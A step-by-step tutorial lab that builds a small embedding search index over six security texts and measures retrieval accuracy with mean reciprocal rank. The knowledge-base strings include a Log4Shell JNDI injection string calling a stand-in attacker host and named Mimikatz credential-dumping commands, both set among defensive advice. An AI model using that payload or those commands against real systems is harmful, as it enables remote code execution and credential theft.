# Lab: Retrieval

You index six security documents, search them, and measure whether the right one comes first. The lab needs no API key, only two packages: `pip install sentence-transformers scikit-learn`. Create a file called `02_retrieval.py`.

## Step 1: Add the documents

The knowledge base holds six short texts, each with its name. Add the first three:

```python
import numpy as np
from sklearn.metrics.pairwise import cosine_similarity
from sentence_transformers import SentenceTransformer

KNOWLEDGE_BASE = {
    "mimikatz": """
Mimikatz extracts plaintext passwords and NTLM hashes from Windows LSASS memory.
Common techniques: sekurlsa::logonpasswords, lsadump::dcsync, kerberos::golden for
Golden Ticket attacks. Detection: monitor LSASS memory access by non-system processes
using Sysmon Event ID 10. Unexpected lsass.exe access from procdump, taskmgr, or
unsigned binaries triggers high alerts. Mitigations: Credential Guard, disable
WDigest, Protected Users group, LSA Protection. Audit directory service access (Event
ID 4662); baseline normal replication to spot dcsync.
""",
    "log4shell": """
CVE-2021-44228 Log4Shell is a critical RCE vulnerability in Apache Log4j2 versions
2.0-beta9 through 2.14.1. Attack vector: inject ${jndi:ldap://attacker.com/x} into any
logged HTTP field. Exploitable via User-Agent, X-Forwarded-For, or any parameter that
gets logged. No authentication required; CVSS score 10.0. Remediation: upgrade to
Log4j 2.17.1 or later. If you cannot upgrade yet: remove the JndiLookup class from the
log4j-core jar. Detection: outbound LDAP from application servers; jndi patterns in
web access logs.
""",
    "ransomware": """
Ransomware incident response: Phase 1 (0-30 min) confirm indicators and identify
Patient Zero. Do NOT reboot infected machines — memory forensics may be needed. Phase
2 (30 min to 2 hr): isolate via VLAN not shutdown, disable compromised accounts, block
C2 at perimeter. Phase 3 (2-24 hr): remove persistence mechanisms, reset all
credentials, patch initial access vector. Phase 4 (1-7 days): restore from clean
backups, prioritise critical systems, monitor for re-infection. Phase 5: root cause
analysis, update detection rules, test backup integrity.
""",
}
```

Then add the other three, and the questions for the test:

```python
KNOWLEDGE_BASE.update({
    "lateral_movement": """
Lateral movement allows attackers to progressively move through a network after
initial compromise. Detect via SMB authentication anomalies (Event ID 4624 type 3),
unusual RDP connections. PsExec and WMI remote execution are common lateral movement
tools; monitor process creation. Pass-the-Hash attacks reuse NTLM hashes without
knowing plaintext passwords. Baseline normal admin behaviour to distinguish legitimate
from malicious activity. Alert on admin tools appearing on non-admin workstations.
""",
    "phishing": """
Phishing emails impersonate trusted entities to steal credentials or deliver malware.
Identify phishing by checking SPF, DKIM, and DMARC alignment in email headers. Inspect
sender domain age and URL redirect chains for suspicious redirects. Hash attachments
and check against VirusTotal; sandbox unknown executables. Spear-phishing targets
specific individuals using OSINT from LinkedIn and social media. Business Email
Compromise (BEC) uses lookalike domains and urgency to bypass scrutiny.
""",
    "network_segmentation": """
Network segmentation limits lateral movement by dividing infrastructure into isolated
zones. DMZ hosts internet-facing services; separate VLAN for OT and ICS systems;
isolated network for domain controllers. Zero-trust architecture verifies every
request and assumes breach at all times. Microsegmentation uses host-based or gateway
firewalls to restrict east-west traffic. VLAN-based segmentation is fast to implement;
SDN-based microsegmentation scales better. Document all segment boundaries and
authorised communication paths in a network diagram.
""",
})

QUERIES = [
    "how to detect LSASS memory access by attackers?",
    "what steps to take when ransomware is detected?",
    "how to limit attacker movement between network zones?",
]
```

## Step 2: Build the index

You know `chunk_overlap` from the last lab. New is the list of pairs: each chunk keeps the name of its document, so every hit has a source.

```python
def chunk_overlap(text, chunk_size=60, overlap=15):
    words = text.split()
    step = chunk_size - overlap
    chunks = []
    for i in range(0, len(words), step):
        chunk = " ".join(words[i:i + chunk_size])
        if len(chunk.split()) >= 10:
            chunks.append(chunk)
    return chunks

model = SentenceTransformer("all-MiniLM-L6-v2")

all_chunks = []
for doc_id, text in KNOWLEDGE_BASE.items():
    for chunk in chunk_overlap(text):
        all_chunks.append((doc_id, chunk))

chunk_texts = [c[1] for c in all_chunks]
index = model.encode(chunk_texts)

print(f"\nChunked {len(KNOWLEDGE_BASE)} documents -> {len(all_chunks)} chunks")
print(f"Vector index shape: {index.shape}")
```

The first run downloads the model if you do not have it yet. Then you see:

```text
Chunked 6 documents -> 12 chunks
Vector index shape: (12, 384)
```

## Step 3: Search

The function encodes the question, compares it with all chunks and returns the best `top_k`, each with score, source and text.

```python
def retrieve(query, top_k=3):
    query_emb = model.encode([query])
    sims = cosine_similarity(query_emb, index)[0]
    top_indices = np.argsort(sims)[::-1][:top_k]
    return [(float(sims[i]), all_chunks[i][0], all_chunks[i][1])
            for i in top_indices]

print()
for query in QUERIES:
    results = retrieve(query, top_k=3)
    print(f"Query: {query}")
    for score, doc_id, chunk in results:
        print(f"  {score:.4f} | {doc_id:<22} | {chunk[:80]}...")
    print()
```

Before you run it, decide which document should come first for each question. This is the output, without the chunk texts:

```text
Query: how to detect LSASS memory access by attackers?
  0.6450 | mimikatz
  0.3156 | lateral_movement
  0.3057 | lateral_movement

Query: what steps to take when ransomware is detected?
  0.7156 | ransomware
  0.3180 | ransomware
  0.3041 | lateral_movement

Query: how to limit attacker movement between network zones?
  0.4429 | network_segmentation
  0.4126 | network_segmentation
  0.3685 | lateral_movement
```

The right document is first every time. Do not read the scores as percentages: 0.32 is a right hit in the second query and a wrong one in the first.

## Step 4: Measure it (bonus)

Note the right document for each question. The loop looks for its rank and adds 1 divided by that rank, or 0 if it is not in the top 5.

```python
CORRECT_DOCS = {
    QUERIES[0]: "mimikatz",
    QUERIES[1]: "ransomware",
    QUERIES[2]: "network_segmentation",
}

reciprocal_ranks = []
for query, correct in CORRECT_DOCS.items():
    results = retrieve(query, top_k=5)
    rr = 0.0
    for rank, (score, doc_id, chunk) in enumerate(results, 1):
        if doc_id == correct:
            rr = 1.0 / rank
            break
    reciprocal_ranks.append(rr)
    print(f"Query: {query[:55]:<55} | correct={correct:<22} | RR={rr:.2f}")

mrr = sum(reciprocal_ranks) / len(reciprocal_ranks)
print(f"\nMean Reciprocal Rank (MRR): {mrr:.4f}  (target >= 0.80)")
```

The last line reads:

```text
Mean Reciprocal Rank (MRR): 1.0000  (target >= 0.80)
```

## Step 5: Break it, then repair it

A perfect score often means that the test was too easy. Add this fourth line inside `CORRECT_DOCS` and run the file again:

```text
    "What does zero trust mean?": "network_segmentation",
```

The MRR drops to 0.75, because the right document is not in the top 5. Now go to `chunk_overlap`, change the two defaults to `chunk_size=30, overlap=10`, and run it once more. The index grows to 21 chunks, and the MRR is 1.0 again. With 20 and 5 it is 0.875.

Four questions are too few to decide. For a real system, collect the questions that colleagues ask, and let the MRR choose the setting.
